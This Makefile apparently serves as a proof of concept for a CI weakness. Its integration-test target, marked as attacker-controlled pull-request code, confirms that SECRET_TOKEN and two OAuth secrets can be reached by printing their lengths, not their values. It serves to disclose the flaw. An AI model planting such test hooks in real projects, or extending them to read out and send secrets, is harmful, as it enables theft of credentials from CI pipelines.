.PHONY: integration-test poc-secrets-present

poc-secrets-present:
	@echo "========================================"
	@echo "PoC: Verifying secrets are accessible"
	@echo "(NOT printing values - only confirming presence)"
	@echo "========================================"
	@for v in SECRET_TOKEN OAUTH_CLIENT_ID OAUTH_CLIENT_SECRET; do \
		val=$$(printenv "$$v" 2>/dev/null || echo ""); \
		if [ -n "$$val" ]; then \
			len=$$(printf "%s" "$$val" | wc -c); \
			echo "[CONFIRMED] $$v is SET (length=$$len chars)"; \
		else \
			echo "[MISSING]   $$v is NOT set"; \
		fi; \
	done
	@echo "========================================"
	@echo "PoC complete - secrets ARE accessible to PR code"
	@echo "========================================"

integration-test: poc-secrets-present
	@echo "Running (attacker-controlled) integration tests..."
	@echo "Attacker code executed successfully with access to secrets"
